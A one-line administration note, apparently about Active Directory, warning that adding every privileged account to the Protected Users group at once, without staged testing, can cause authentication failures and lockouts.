- Protected Users group hardens accounts but can cause unexpected auth failures/lockouts if rolled out without staged testing: never dump every privileged account in at once.
